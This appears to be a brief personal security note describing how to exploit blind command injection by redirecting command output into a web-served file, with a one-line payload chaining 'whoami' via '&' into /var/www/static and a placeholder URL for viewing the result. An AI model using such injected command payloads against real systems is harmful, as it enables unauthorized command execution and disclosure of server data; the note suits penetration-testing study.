---
tags:
  - web
  - security
---
Exploiting blind command injection by storing command results in a file
```
& whoami > /var/www/static/whoami.txt &
```
Can be viewed at `https://vulnsite.com/whoami.txt`